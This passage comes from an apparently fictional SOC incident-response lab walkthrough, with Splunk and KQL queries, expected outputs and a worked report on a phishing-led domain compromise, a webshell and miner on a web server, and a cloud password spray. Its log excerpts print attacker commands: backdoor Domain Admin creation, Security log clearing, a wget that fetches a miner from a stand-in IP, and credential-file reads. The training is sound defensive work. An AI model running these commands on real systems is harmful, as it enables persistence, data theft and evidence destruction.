2026-12-09T11:55:40Z    system       cmd.exe                    wevtutil.exe    wevtutil  cl Security

DeviceName                  InitiatingProcessFileName  Queries  First                 Last                         Resolvers
srv-file-01.meridian.local  powershell.exe             636      2026-12-09T11:20:00Z  2026-12-09T11:47:58.808328Z  ['203.0.113.53']

Timestamp               DeviceName                  AccountName  LogonType  RemoteIP     RemoteDeviceName  IsLocalAdmin
2026-12-09T10:38:12.4Z  srv-file-01.meridian.local  m.reyes      Network    10.10.20.57  WS-FIN-07         True
2026-12-09T13:15:02Z    dc01.meridian.local         svc_bkp      Network    10.10.20.57  WS-FIN-07         True
```

**What just happened.**

- **10:52:30-45, backdoor:** from the SYSTEM shell on SRV-FILE-01, `net user svc_bkp P@ssw0rd!2026 /add /domain`
  and `net group "Domain Admins" svc_bkp /add /domain`, executed on **DC01** as m.reyes (4720 + 4728).
  Domain-level persistence that survives reimaging WS-FIN-07.
- **11:05:10, collection:** `rar a -hp1qaz@WSX` packed the whole Finance share into an encrypted archive,
  `C:\PerfLogs\q4.rar`.
- **11:20:00-11:47:58, exfiltration:** `dnsx.ps1` sent **636** DNS TXT queries under `t.exfil-dns.test`
  straight to the external resolver **203.0.113.53**, bypassing the company DNS server on DC01.
- **11:55:40, clean-up:** `wevtutil cl Security` cleared SRV-FILE-01's Security log (event 1102). The local
  log is gone, **but every event before it was already in the SIEMs**: that is why central logging matters.
- **13:15:02, backdoor used:** `svc_bkp` logged on to DC01 over the network from WS-FIN-07.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `EventID in (4720, 4728, 1102)` | User created, member added to a global security group, audit log cleared. |
| `Activity` | The event's description, handy in a report. |
| `InitiatingProcessFileName in~ ("cmd.exe", "net.exe", "psexesvc.exe")` | Everything started from the attacker's shell (and its `net` children). |
| `ActionType == "DnsQueryResponse"` / `AdditionalFields.DnsQueryString` | Defender's DNS events and the queried name, stored in a JSON column. |
| `make_set(RemoteIP)` | The list of distinct DNS servers asked: here only the external one. |
| `RemoteIP != "10.10.20.11"` | Leaves out m.reyes' normal logons from his own admin workstation. |

**How this leads to the next step.** You know what the attacker did on three hosts. Is that all? Scoping
means checking **everything** for the same indicators.

---

### Step 9 - Scope INC-A

**The idea.** "Assume an attacker's first host is not their last" (triage checklist). Scoping searches every
host for the incident's indicators, checks the other recipients, and lists every account that must be
treated as compromised. Write down what you checked and found **clean** too.

**What we're going to do.** Search all Sysmon data for contact with the attacker's domains and IP range,
host by host.

**Do it.** In Splunk (**All time**):

```spl
index=sysmon ((EventID=22 QueryName="*.test") OR (EventID=3 DestinationIp="203.0.113.*"))
| eval ioc=if(EventID==22, replace(QueryName, "^.*?([^.]+\.test)$", "\1"), DestinationIp)
| stats count by Computer ioc
```
<!-- expect: WS-FIN-07.meridian.local; SRV-FILE-01.meridian.local; exfil-dns.test; 203.0.113.66 -->

**What you should see.**

```text
Computer                    ioc                    count
SRV-FILE-01.meridian.local  203.0.113.53           1
SRV-FILE-01.meridian.local  exfil-dns.test         636
WS-FIN-07.meridian.local    203.0.113.66           867
WS-FIN-07.meridian.local    203.0.113.80           2
WS-FIN-07.meridian.local    cloudmetrics-api.test  158
WS-FIN-07.meridian.local    dropzone-share.test    1
```

**What just happened.** Only **two** hosts touched attacker infrastructure: **WS-FIN-07** (C2 .66, stager .80)
and **SRV-FILE-01** (DNS exfiltration via .53). **DC01** was touched only through authentication (the
svc_bkp account and logon), with no implant seen. The other recipients did **not** open the attachment
(step 4: only WS-FIN-07 has an Excel process with that file). Accounts to treat as compromised:
**j.harlow** (the implant ran as her), **m.reyes** (dumped from LSASS **and** typed on a command line),
**svc_bkp** (attacker-made Domain Admin), and every credential cached on WS-FIN-07. Because Domain Admin
was obtained, plan a **krbtgt double reset**. Checked and clean: WS-FIN-02, WS-FIN-04, WS-HR-03,
WS-SALES-11 and WS-IT-01 (no attacker infrastructure, no attachment opened).

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `(EventID=22 QueryName="*.test")` | Sysmon DNS queries for any `.test` domain (the lab's attacker domains). |
| `(EventID=3 DestinationIp="203.0.113.*")` | Sysmon network connections to the attacker's IP range. |
| `if(EventID==22, ..., DestinationIp)` | For DNS events take the domain, for connections the IP. |
| `replace(QueryName, "^.*?([^.]+\.test)$", "\1")` | Shorten `a.b.t.exfil-dns.test` to `exfil-dns.test` (last label before `.test`). |
| `stats count by Computer ioc` | One row per host and indicator. |

**How this leads to the next step.** INC-A is scoped. INC-B happened hours earlier, on a server facing
the internet.

---

## Phase: Respond - incident analysis (RS.AN), INC-B and INC-C

### Step 10 - INC-B: the web server WEB-01

**The idea.** Internet-facing servers are scanned and attacked all day. The analyst's questions: did any
of it **succeed**, and what did the attacker do next? Linux auth logs answer the first; web logs and sudo
logs answer the second.

**What we're going to do.** Count the SSH brute force, find the success and the sudo command, and list
the web clients and the webshell commands.

**Do it.** In Splunk (**All time**), one search after the other:

```spl
index=linux sourcetype=linux_secure src=198.51.100.23
| stats count(eval(action="failure")) AS failures count(eval(action="success")) AS successes dc(user) AS users_tried by src
```
<!-- expect: 198.51.100.23; 411; 1; 7 -->

```spl
index=linux sourcetype=linux_secure process=sudo sudo_user=deploy
| table _time sudo_user run_as command
```
<!-- expect: deploy; root; /var/www/html/uploads/img.php -->

```spl
index=web (clientip=198.51.100.23 OR clientip=198.51.100.200)
| stats count min(_time) AS first max(_time) AS last values(status) AS statuses by clientip useragent
| eval first=strftime(first,"%H:%M:%S"), last=strftime(last,"%H:%M:%S")
```
<!-- expect: Nikto; 132; python-requests/2.31.0; 198.51.100.23 -->

```spl
index=web clientip=198.51.100.23 uri_path="/uploads/img.php"
| table _time uri_query status
| sort _time
```
<!-- expect: c=id; wget; xmrig; crontab -->

**What you should see.**

```text
src            failures  successes  users_tried
198.51.100.23  411       1          7

_time                          sudo_user  run_as  command
2026-12-09T02:08:43.103+00:00  deploy     root    /usr/bin/cp /tmp/img.php /var/www/html/uploads/img.php

clientip        useragent                                                 count  first     last      statuses
198.51.100.200  Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000003)  132    01:10:04  01:11:09  ['403', '404']
198.51.100.23   python-requests/2.31.0                                    10     02:15:09  02:30:00  200

_time                          uri_query                                                 status
2026-12-09T02:15:09.000+00:00  c=id                                                      200
2026-12-09T02:17:23.496+00:00  c=uname%20-a                                              200
...
2026-12-09T02:21:54.714+00:00  c=cat%20/var/www/html/config.php                          200
...
2026-12-09T02:26:10.816+00:00  c=wget%20-q%20http%3A//203.0.113.80/xmrig%20-O%20/tmp/.x  200
2026-12-09T02:28:16.177+00:00  c=chmod%20%2Bx%20/tmp/.x                                  200
2026-12-09T02:30:00.164+00:00  c=crontab%20-l                                            200
```

**What just happened.** The story of the night: **01:10:04-01:11:09** a Nikto scan from 198.51.100.200 (132
requests, all 403/404: it found nothing). **02:00:12-02:06** an SSH brute force from **198.51.100.23**: 411
failures across 7 usernames, then **1 success**: `deploy` logged in with a password at **02:06:31**. At
**02:08:43** `deploy` used sudo to copy a PHP **webshell** into the web root
(`/var/www/html/uploads/img.php`, SHA256 `6027ee1d...ddc8c6`). From **02:15 to 02:30** the same IP sent ten
commands through `img.php?c=` with a Python script: `id`, `uname -a`, `cat /etc/passwd`, `ls -la /var/www/html`,
`cat /var/www/html/config.php` (credential hunting), `ps aux`, `netstat -antp`,
**`wget -q http://203.0.113.80/xmrig -O /tmp/.x`** (a cryptominer), `chmod +x /tmp/.x`, `crontab -l`. Goal:
cryptomining, and probably the database password from `config.php`. Note **203.0.113.80**: you have seen
that IP before.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `count(eval(action="failure")) AS failures` | Counts only events where the condition is true. |
| `dc(user) AS users_tried` | Distinct usernames tried. |
| `process=sudo sudo_user=deploy` / `run_as command` | sudo log lines by `deploy`: which user it became and the command. |
| `values(status) AS statuses` | The list of HTTP status codes each client got. |
| `strftime(first,"%H:%M:%S")` | Turns epoch seconds into a readable time (UTC). |
| `uri_path="/uploads/img.php"` / `uri_query` | Requests to the webshell, and the `c=...` command each one carried (URL-encoded: `%20` is a space). |

**How this leads to the next step.** Between the web attack and the phishing, a third attacker tried the
company's cloud accounts.

---

### Step 11 - INC-C: the password spray in Entra ID

**The idea.** A **password spray** tries one common password against many accounts, to stay under lockout
limits. The rows that matter are the successes. And MFA only protects you if the sign-in **can** do MFA.

**What we're going to do.** Summarise the spray from its source IP, then look at the one success closely.

**Do it.** In the KQL console:

```kql
SigninLogs
| where IPAddress == "198.51.100.77"
| summarize Attempts = count(), Accounts = dcount(UserPrincipalName), Successes = countif(ResultType == "0"), First = min(TimeGenerated), Last = max(TimeGenerated) by IPAddress, Country = tostring(LocationDetails.countryOrRegion), ClientAppUsed
```
<!-- expect: 198.51.100.77; NL; Authenticated SMTP; 40 -->

```kql
SigninLogs
| where IPAddress == "198.51.100.77" and ResultType == "0"
| project TimeGenerated, UserPrincipalName, AppDisplayName, ClientAppUsed, AuthenticationRequirement, UserAgent, Location
```
<!-- expect: a.okafor@meridianfreight.com; BAV2ROPC; singleFactorAuthentication; Office 365 Exchange Online -->

**What you should see.**

```text
IPAddress      Country  ClientAppUsed       Attempts  Accounts  Successes  First                 Last
198.51.100.77  NL       Authenticated SMTP  40        40        1          2026-12-09T05:00:03Z  2026-12-09T05:04:46.168294Z

TimeGenerated                UserPrincipalName             AppDisplayName              ClientAppUsed       AuthenticationRequirement   UserAgent  Location
2026-12-09T05:02:13.292909Z  a.okafor@meridianfreight.com  Office 365 Exchange Online  Authenticated SMTP  singleFactorAuthentication  BAV2ROPC   NL
```

**What just happened.** From **05:00:03 to 05:04:46**, 198.51.100.77 (Netherlands) tried **40 accounts**
once each (36 wrong passwords, 3 accounts that don't exist: lesson 13, step 3) over **Authenticated
SMTP**, with the user agent `BAV2ROPC` (legacy basic authentication). **a.okafor succeeded at 05:02:13**
with **single-factor** authentication. Legacy protocols cannot do MFA, so MFA policies that only cover
modern apps never applied. With her mailbox the attacker can read mail, send internal phishing or fake
invoices (BEC) and set forwarding rules. Her own sign-ins later that day came from the office
(192.0.2.10) and from home (GB).

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `where IPAddress == "198.51.100.77"` | Everything from the spraying IP. |
| `Country = tostring(LocationDetails.countryOrRegion)` | Reads the country from a JSON column and names it. |
| `countif(ResultType == "0")` | Successful sign-ins (`"0"` = success, a string). |
| `ClientAppUsed` | The protocol: `Authenticated SMTP` is legacy auth. |
| `AuthenticationRequirement` | `singleFactorAuthentication` = password only, no MFA. |
| `UserAgent` `BAV2ROPC` | Microsoft's marker for legacy basic-auth sign-ins. |

**How this leads to the next step.** Three incidents on one day. Your lead will ask: is this one attacker?

---

### Step 12 - Related or not?

**The idea.** Attribution is tempting and often wrong. Separate **facts** (shared infrastructure, timing,
techniques) from **assessments**, and give a confidence level. Shared infrastructure is the strongest
link you can show from logs.

**What we're going to do.** Search for the IP that appeared in both INC-A and INC-B across two data sources.

**Do it.** In Splunk (**All time**):

```spl
(index=zeek sourcetype="zeek:conn" id.resp_h="203.0.113.80") OR (index=web uri_query="*203.0.113.80*")
| eval who=coalesce(clientip, 'id.orig_h')
| stats count min(_time) AS first by index who
| eval first=strftime(first, "%H:%M:%S")
```
<!-- expect: 198.51.100.23; 10.10.20.57; 02:26:10; 09:31:43 -->

**What you should see.**

```text
index  who            count  first
web    198.51.100.23  1      02:26:10
zeek   10.10.20.57    2      09:31:43
```

**What just happened.** **203.0.113.80** served INC-A's stager to WS-FIN-07 (10.10.20.57) at 09:31:43, and
INC-B's webshell told WEB-01 to download the miner from it at 02:26:10. That is a **fact**: shared
infrastructure. The rest: INC-A uses 203.0.113.0/24 (C2 .66, stager .80, DNS resolver .53) and targeted
phishing; INC-B looks like opportunistic internet noise (Nikto, SSH brute force, a miner) from
198.51.100.23/.200; INC-C is a commodity spray from 198.51.100.77. **Assessment, low confidence:** likely
separate actors on the same day, but the shared server means INC-A and INC-B cannot be ruled unrelated
(a shared hosting provider, or the same actor). Report the overlap as a fact and the attribution as an
assessment.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `(index=zeek ... id.resp_h="203.0.113.80") OR (index=web uri_query="*203.0.113.80*")` | Internal hosts that connected to the IP, **or** web requests that mention it. |
| `coalesce(clientip, 'id.orig_h')` | Take `clientip` (web) if present, else `id.orig_h` (Zeek). Field names with dots need single quotes in `eval`. |
| `stats count min(_time) AS first by index who` | One row per data source and client, with the first time seen. |
| `strftime(first, "%H:%M:%S")` | Readable time. |

**How this leads to the next step.** Analysis is done. Now the decisions: what to contain, in which order,
and how to clean up.

---

## Phase: Respond - mitigation (RS.MI) and Recover (RC.RP)

### Step 13 - Contain, eradicate, recover

**The idea.** **Containment** stops the damage now; **eradication** removes every foothold; **recovery**
returns systems to service and watches them. Order matters: if you disable the backdoor account but leave
the C2 running, the attacker sees it and uses their other access. INC-A's containment must happen **in one
coordinated window**. INC-B and INC-C can go immediately.

**What we're going to do.** Use the SOAR's approval queue for the containment it proposes: approve what
your plan needs, reject what would hurt, and write the rest of the plan.

**Do it.** On http://localhost:5000, open each case marked **approval needed** and decide (use lesson 12 if
you are unsure). Approve: WS-FIN-07 isolation (the nltest case), the password-spray case (disable a.okafor),
the SSH and webshell cases (disable `deploy`, isolate WEB-01). Reject: "Possible beaconing" (six
workstations) and the DC01 isolation. Then list what was recorded, in PowerShell in
`C:\Users\omara\soc-lab`:

```powershell
Get-Content soar\state\containment.json
Get-Content soar\state\disabled_users.json
```

**What you should see.** The approval questions waiting in the queue after step 1 (one per case):

```text
Isolate WS-FIN-07 from the network? (risk score 100)
Isolate SRV-FILE-01 from the network? (risk score 70)
Isolate DC01 from the network? (risk score 95)
Isolate the host(s) that opened the document: ws-fin-07.meridian.local?
Isolate WS-FIN-07?
Isolate SRV-FILE-01, WS-FIN-07?
Isolate WS-IT-01, WS-HR-03, WS-FIN-02, WS-FIN-04, WS-FIN-07, WS-SALES-11?
Disable compromised account(s) deploy and isolate WEB-01 for forensics?
Webshell used 10 time(s). Isolate WEB-01 and preserve /var/www/html/uploads for forensics?
Disable and revoke sessions for a.okafor@meridianfreight.com?
```

Each approval adds a record such as `"WS-FIN-07": {"case": 3, "action": "isolate", "time": "..."}` to
`containment.json`, and disabled accounts to `disabled_users.json`.

**What just happened.** The SOAR proposes host-by-host actions; the incident plan is wider. The full plan:

| Order | Action | Target | Why |
|---|---|---|---|
| A1 | Isolate (Defender "Full"), no reboot | WS-FIN-07, SRV-FILE-01 | Active C2 and exfil host; keep memory for forensics |
| A2 | Disable account | svc_bkp | Attacker's Domain Admin |
| A3 | Reset passwords, revoke sessions | m.reyes, j.harlow | Dumped from LSASS / typed on a command line |
| A4 | Block at the firewall + DNS sinkhole | 203.0.113.0/24, `*.cloudmetrics-api.test`, `*.dropzone-share.test`, `*.exfil-dns.test` | Cut C2, stager, exfiltration |
| A5 | Allow outbound DNS only from DC01 | perimeter | Closes the DNS tunnel path |
| B | Block 198.51.100.23/.200; disable `deploy`; isolate WEB-01; snapshot its disk | WEB-01 | Webshell, miner |
| C | Disable a.okafor, revoke sessions, reset password; block 198.51.100.77; check inbox rules, forwarding, sent items | Entra ID / Exchange Online | Mailbox takeover |

A1-A5 go **together**, in one window. **Eradication:** WS-FIN-07: remove the Run key, the task and the
implant, then **reimage** (admin-level compromise). SRV-FILE-01: remove PSEXESVC, `q4.rar`, `dnsx.ps1`;
rebuild; review Finance share permissions. Domain: delete svc_bkp, review all privileged groups and recent
4720/4728 events, **reset krbtgt twice** (with replication time in between), reset every admin and service
account whose credentials touched WS-FIN-07. WEB-01: remove `img.php` and `/tmp/.x`, check crontabs,
systemd units and `authorized_keys`, rotate the secrets in `config.php`, rebuild from a known-good image.
Mail: purge the phishing email from every mailbox (by sender and SHA256). **Recovery:** restore from clean
images, re-enable Defender with tamper protection, reconnect after a 48-hour watch (beacons, DNS volume,
new admin logons), and monitor the IOCs and svc_bkp-style account creation for 30 days.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| **Approve** / **Reject** on a case | Resumes the playbook's containment step / stops it (lesson 12, step 5). |
| `Get-Content soar\state\containment.json` | The simulated isolations: host, case, action, time. |
| `Get-Content soar\state\disabled_users.json` | The simulated account disables. |
| "Full" isolation | Defender cuts all network traffic except to Defender itself, so you can still investigate. |
| krbtgt double reset | Resetting twice invalidates every Kerberos ticket, including forged "golden tickets". |

**How this leads to the next step.** The fire is out. A good response also stops the next fire: what
failed, and what do we change?

---

## Phase: Improve (ID.IM)

### Step 14 - Lessons learned

**The idea.** **Root cause** is the first control that failed; **contributing factors** made it worse or
slower to see. Every finding needs a concrete fix, an owner and, where it applies, the **detection gap** it
relates to. Base findings on evidence, not on opinion.

**What we're going to do.** Check one finding with data (is legacy authentication used by anyone legitimate?),
then write the list.

**Do it.** In the KQL console:

```kql
SigninLogs
| summarize SignIns = count(), Successes = countif(ResultType == "0"), Accounts = dcount(UserPrincipalName) by ClientAppUsed, AuthenticationRequirement
| order by SignIns desc
```
<!-- expect: Authenticated SMTP; singleFactorAuthentication; multiFactorAuthentication; Browser -->

**What you should see.**

```text
ClientAppUsed                    AuthenticationRequirement   SignIns  Successes  Accounts
Authenticated SMTP               singleFactorAuthentication  40       1          40
Browser                          singleFactorAuthentication  18       14         9
Mobile Apps and Desktop clients  singleFactorAuthentication  17       17         10
Mobile Apps and Desktop clients  multiFactorAuthentication   10       10         6
Browser                          multiFactorAuthentication   7        7          5
```

**What just happened.** The only `Authenticated SMTP` sign-ins of the whole day are the 40 from the spray.
So blocking legacy authentication breaks nothing for staff: a recommendation you can make with evidence.
(The many single-factor *modern* sign-ins are a second finding: MFA is not enforced for everyone.) The full
list:

| # | Finding | Recommendation | Owner | Priority |
|---|---|---|---|---|
| 1 | Admin RDP to a workstation left domain-admin-capable credentials in LSASS | Tiered admin model, privileged access workstations, Credential Guard, LAPS; deny admin logons to workstations | IT | High |
| 2 | Users are local admins (enabled the UAC bypass and Defender tampering) | Remove local admin; just-in-time elevation | IT | High |
| 3 | A macro from an internet email ran | Block macros in files from the internet (Mark of the Web); ASR rule "Block Office applications from creating child processes" | IT / Security | High |
| 4 | Legacy authentication bypassed MFA | Conditional Access: block legacy authentication; disable SMTP AUTH per mailbox; enforce MFA for all | IAM | High |
| 5 | Weak password, password SSH on an internet server; `deploy` could sudo-write the web root | Key-only SSH, fail2ban / Wazuh active response, admin access via VPN or bastion; least-privilege sudo | Ops | High |
| 6 | Outbound DNS to any resolver allowed | Allow DNS only from internal resolvers; DNS analytics | Network | Medium |
| 7 | Defender switched off by a local admin | Tamper protection; treat "AV disabled" alerts as high priority | Security | High |
| 8 | Detection gaps (T1570 tool transfer, T1078.002 valid domain accounts, discovery via `cmd /c`) and a noisy beaconing rule | Add the lesson 09/11 rules with tests; exclude signed Microsoft 365 traffic from beaconing; fix SOAR auto-blocking (lesson 12) | SOC | Medium |
| 9 | First alert at 09:31, no response for hours | 24/7 triage or on-call paging for high-severity alerts; response-time targets | SOC lead | High |

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `summarize ... by ClientAppUsed, AuthenticationRequirement` | Sign-ins per protocol and per MFA status. |
| `Successes = countif(ResultType == "0")` | How many of them worked. |
| `Accounts = dcount(UserPrincipalName)` | How many people use each protocol. |

**How this leads to the next step.** You have every piece. The last step turns them into the report your
lead asked for.

---

## Phase: Report and communicate (RS.CO, RC.CO)

### Step 15 - Write the report, then check it

**The idea.** A report is for people who were not there: a manager who reads one minute, an IT team who
must act, an auditor a year from now. Facts with evidence; assessments marked as such; times in UTC.

**What we're going to do.** Fill in the template you opened in "Before you start", then (only then)
compare your facts with the lab's ground truth and with the worked report below.

**Do it.** In VS Code, fill in every section of `INC-2026-1209-report.md` (in your Documents folder): executive
summary, timeline, scope, IOCs, ATT&CK mapping, response actions, root cause, lessons learned, and the key
queries from steps 1-14 as an appendix. When you are done, check your facts, in PowerShell in
`C:\Users\omara\soc-lab`:

```powershell
.\lab facts
```

**What you should see.** `.\lab facts` prints the scenario's ground truth as JSON (spoilers). Trimmed:

```text
  "phish": {
    "sender": "payroll-notice@meridian-freight-hr.test",
    "sender_ip": "198.51.100.140",
    "attachment": "Q4_Payroll_Adjustment.xlsm",
    "recipients": [ ...5 addresses... ],
    "inbox_recipients": 4,
    "time": "2026-12-09T09:12:07+00:00"
  },
  "initial_execution": { "host": "WS-FIN-07", "user": "j.harlow", "time": "2026-12-09T09:31:22+00:00", ... },
  "c2": { "domain": "sync.cloudmetrics-api.test", "ip": "203.0.113.66", "interval_seconds": 60, "jitter_pct": 10, "beacons": 865, ... },
  "backdoor_account": { "name": "svc_bkp", "group": "Domain Admins", "created_by": "m.reyes", "created_on": "DC01", ... },
  "dns_exfil": { "host": "SRV-FILE-01", "resolver": "203.0.113.53", "queries": 636, ... },
  "ssh_bruteforce": { "src_ip": "198.51.100.23", "failed_attempts": 411, "compromised_account": "deploy", ... },
  "password_spray": { "src_ip": "198.51.100.77", "accounts_targeted": 40, "existing_accounts": 37, "nonexistent_accounts": 3, ... }
```

**What just happened.** Every fact in your report should match. Two small differences are normal and worth
understanding: `beacons: 865` counts the regular `POST /api/v2/telemetry` beacons, while your 867
connections also include the PsExec download (`GET /api/v2/res/pe`) and the LSASS dump upload; and the SSH
success is `02:06:30.1` in the facts but logged at `02:06:31` (log lines carry whole seconds). Then compare
your report with the worked one below. The [template](../docs/templates/incident-report.md) stays as it
is, for your next incident.

<details><summary>Worked report: INC-2026-1209 (open only after you have written yours)</summary>

#### Incident Report - INC-2026-1209: Phishing-led domain compromise with data exfiltration, web server compromise and cloud account takeover

| Field | Value |
|---|---|
| Report status | Final (lab) |
| Severity | **Critical** (INC-A), High (INC-B), High (INC-C) |
| Incident category | Malware + domain compromise + data exfiltration; unauthorized access; account compromise |
| Detection source | Defender alert "Suspicious PowerShell command line" (raised 09:31:50, in Sentinel 09:33:50), Sigma/Splunk "Office Application Spawning a Shell or Script Host", Wazuh rule 100110 |
| Date opened / closed (UTC) | day+1 08:00 / day+1 (lab) |
| Incident lead | SOC analyst (you) |
| Distribution | SOC, IR, IT operations, CISO - TLP:AMBER |

All times are UTC on the scenario day.

##### 1. Executive summary

On the scenario day three attacks hit Meridian Freight. **(A)** A phishing email with a fake payroll
spreadsheet infected a Finance PC at 09:31. Within three hours the attacker stole an IT administrator's
password from that PC, used it to reach the Finance file server, created a hidden Domain Administrator
account, and smuggled a password-protected archive of the Finance share out of the network through DNS. The
attacker kept control until the end of the day. **(B)** Overnight, an internet attacker guessed the password
of the web server's `deploy` account, installed a webshell and downloaded a cryptominer. **(C)** At 05:00 a
password-spray attack broke into one mailbox (a.okafor) through an old email protocol that bypasses MFA.
**Impact:** Finance share data must be considered stolen. Domain admin rights were obtained, so the whole
Windows domain must be treated as compromised until the credential resets are done. **Status:** contained;
eradication in progress. **Decisions needed:** approve a domain-wide privileged password and krbtgt reset,
disable legacy authentication tenant-wide, and a legal/privacy review of the Finance data loss.

##### 2. Timeline (UTC)

| Time | Host / identity | Event | Evidence | ATT&CK |
|---|---|---|---|---|
| 01:10:04 | WEB-01 / 198.51.100.200 | Nikto scan, 132 requests (403/404) | `index=web` | T1595.002 |
| 02:00:12 | WEB-01 / 198.51.100.23 | SSH brute force: 411 failures, 7 usernames | linux_secure, Wazuh 5763 | T1110.001 |
| 02:06:31 | WEB-01 / deploy | Successful SSH login with a password | linux_secure, Wazuh 40112 | T1078.003 |
| 02:08:43 | WEB-01 / deploy to root | `sudo cp /tmp/img.php /var/www/html/uploads/img.php` (webshell) | linux_secure sudo | T1505.003 |
| 02:15-02:30 | WEB-01 | 10 webshell commands incl. `wget` of xmrig from 203.0.113.80 | nginx log, Wazuh 100210 | T1505.003, T1105 |
| 05:00:03 | Entra ID / 198.51.100.77 | Password spray: 40 accounts over SMTP AUTH | SigninLogs | T1110.003 |
| 05:02:13 | a.okafor | Successful single-factor legacy sign-in | SigninLogs | T1078.004 |
| 08:47:05 | WS-FIN-07 / m.reyes | IT admin RDP (type 10, elevated) from WS-IT-01: credentials cached | 4624 | (root cause) |
| 09:12:07 | 5 mailboxes | Phishing `Q4_Payroll_Adjustment.xlsm` (4 Inbox, 1 Junk) | EmailEvents | T1566.001 |
| 09:31:22 | WS-FIN-07 / j.harlow | Attachment opened in Excel | DeviceProcessEvents | T1204.002 |
| 09:31:40 | WS-FIN-07 | Macro: `cmd /c powershell -nop -w hidden -enc ...` | Sysmon 1 | T1059.003, T1059.001 |
| 09:31:43-46 | WS-FIN-07 | Downloads `a.ps1` and `msteamsupd.exe` from 203.0.113.80 | Zeek http | T1105 |
| 09:31:50 | WS-FIN-07 | **First alert** (Defender "Suspicious PowerShell command line"; Sentinel 09:33:50) | AlertInfo / SecurityAlert | - |
| 09:31:52-56 | WS-FIN-07 | Run key TeamsUpdater + task `\Microsoft\Windows\OneDriveSync Health` | Sysmon 13, 4698 | T1547.001, T1053.005 |
| 09:32:03 | WS-FIN-07 | Implant starts; beacons every ~60 s to sync.cloudmetrics-api.test | Sysmon 3, RITA 0.994 | T1071.001 |
| 10:02:10-10:03:43 | WS-FIN-07 | whoami, net group "Domain Admins", nltest, ipconfig, net view | Sysmon 1 | T1033, T1069.002, T1482, T1016, T1135 |
| 10:10:20 | WS-FIN-07 | UAC bypass via ms-settings + fodhelper | Sysmon 13, DeviceProcessEvents | T1548.002 |
| 10:11:40 | WS-FIN-07 | Defender real-time protection disabled, exclusion added | Sysmon 1, Defender 5001 | T1685 |
| 10:15:03 | WS-FIN-07 | LSASS dump via comsvcs.dll MiniDump | Sysmon 1/10/11 | T1003.001 |
| 10:16:31 | WS-FIN-07 | 3.2 MB upload to the C2 (the dump) | Zeek conn/http | T1041 |
| 10:20:02 | WS-FIN-07 | Dump deleted | DeviceProcessEvents | T1070.004 |
| 10:36:50 | WS-FIN-07 | `pe.exe` (renamed PsExec) written to C:\Users\Public | Sysmon 11 | T1570 |
| 10:38:12 | WS-FIN-07 to SRV-FILE-01 | PsExec as m.reyes (password on the command line), PSEXESVC | 4648, 4624, 7045 | T1021.002, T1569.002, T1078.002 |
| 10:52:31-45 | DC01 | svc_bkp created and added to Domain Admins as m.reyes | 4720, 4728 | T1136.002, T1098 |
| 11:05:10 | SRV-FILE-01 | Finance share archived with a password (q4.rar) | Sysmon 1 | T1560.001 |
| 11:20:00-11:47:58 | SRV-FILE-01 | 636 DNS TXT queries to 203.0.113.53 (exfiltration) | Sysmon 22, Zeek dns | T1048.003 |
| 11:55:40 | SRV-FILE-01 | Security log cleared | 1102 | T1685.005 |
| 13:15:02 | DC01 / svc_bkp | Backdoor account logs on from WS-FIN-07 | 4624 | T1078.002 |
| 23:58:13 | WS-FIN-07 | Still beaconing at the end of the data | Sysmon 3 | T1071.001 |

**Dwell time (INC-A):** first malicious event 09:12 (email) / 09:31:40 (execution); first alert 09:31:50,
about 10 seconds to *detect*, but nobody *responded* during the day, so the attacker had about 14 hours.
**Time to contain:** the start of the next shift.

##### 3. Scope

| Type | Affected | How confirmed | Checked, not affected |
|---|---|---|---|
| Hosts | WS-FIN-07, SRV-FILE-01, DC01 (authentication only), WEB-01 | Sysmon/Defender process + network, Security logs, Linux logs | WS-FIN-02, WS-FIN-04, WS-HR-03, WS-SALES-11, WS-IT-01: no attacker infrastructure, no attachment opened |
| User accounts | j.harlow, m.reyes, svc_bkp (attacker-made), deploy (WEB-01) | Process accounts, 4624/4648/4720/4728, sshd | p.nakamura, d.whitfield, s.ibrahim, l.moreau received but did not open |
| Cloud identities | a.okafor | SigninLogs success from the spray IP | 36 sprayed accounts failed; 3 did not exist |
| Data | `D:\Shares\Finance\*` (archived, exfiltrated via DNS); LSASS memory of WS-FIN-07; WEB-01 `config.php` read | rar/dnsx command lines, 636 DNS queries, 3.2 MB upload | - |
| Network egress | 203.0.113.66 (C2), .80 (stager / miner), .53 (DNS) | Zeek, Suricata, RITA | - |

##### 4. Indicators of compromise

| Type | Value | Context | First / last seen | Source |
|---|---|---|---|---|
| Domain | sync.cloudmetrics-api.test | QuillBeacon C2 | 09:32 / 23:58 | Sysmon 22, Zeek, TI |
| IP | 203.0.113.66 | C2 server | 09:32 / 23:58 | Zeek conn, TI |
| Domain / IP | files.dropzone-share.test / 203.0.113.80 | Stager; also served the WEB-01 miner | 09:31 (INC-A), 02:26 (INC-B) | Zeek http, nginx |
| Domain / IP | t.exfil-dns.test / 203.0.113.53 | DNS exfiltration channel / resolver | 11:20 / 11:47 | Sysmon 22, Zeek dns |
| URL | http://files.dropzone-share.test/a.ps1, /dl/msteamsupd.exe | Stage 2 and implant | 09:31 | Zeek http |
| SHA256 | 88a8cccf1402de2accc7ff68c028b073e5d2357421d20f83a95ce9c17a372987 | msteamsupd.exe (QuillBeacon) | 09:31 | Sysmon, Zeek files, TI, YARA |
| SHA256 | f709218d3ab670365d9e7c79e7f2bd05a194150b3c5e2e44855c3ef51c89bdf0 | Q4_Payroll_Adjustment.xlsm | 09:12 | EmailAttachmentInfo, YARA |
| SHA256 | 6027ee1dab2e7edcc58e79d6d63b3511bc4bd0639cf180633dcded6533ddc8c6 | img.php webshell | 02:08 | YARA, FIM |
| File path | C:\Users\j.harlow\AppData\Roaming\Microsoft\Teams\update\msteamsupd.exe; C:\Users\Public\pe.exe; C:\Users\Public\lsass.dmp; C:\PerfLogs\q4.rar; C:\PerfLogs\dnsx.ps1; /var/www/html/uploads/img.php; /tmp/.x | Attacker files | 02:08-11:20 | Sysmon 11, sudo log |
| Registry / task | HKCU\...\CurrentVersion\Run\TeamsUpdater; \Microsoft\Windows\OneDriveSync Health; HKCU\Software\Classes\ms-settings\Shell\Open\command | Persistence / UAC bypass | 09:31-10:10 | Sysmon 13, 4698 |
